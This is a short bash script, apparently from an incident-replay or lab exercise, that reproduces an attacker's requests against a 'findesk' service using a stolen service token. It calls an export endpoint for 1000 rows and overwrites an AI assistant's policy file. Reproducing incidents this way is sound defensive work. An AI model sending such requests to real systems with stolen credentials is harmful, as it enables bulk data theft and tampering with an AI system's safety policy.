#!/usr/bin/env bash
# The attacker's two requests, sent with the copy of the service token the attacker holds.
# Usage: attacker.sh <base url> <token>. ./findesk attack runs this with the token of this incident.
set -u
base="$1"; token="$2"
here="$(cd "$(dirname "$0")" && pwd)"
code() { curl -s -o /dev/null -w '%{http_code}' "$@"; }
echo "export tool   : HTTP $(code -X POST "$base/ops/export" -H "Authorization: Bearer $token" -H 'Content-Type: application/json' -d '{"rows": 1000}')"
echo "policy change : HTTP $(jq -n --rawfile c "$here/assistant-policy.changed.yaml" '{content: $c}' | code -X PUT "$base/ops/policy" -H "Authorization: Bearer $token" -H 'Content-Type: application/json' -d @-)"
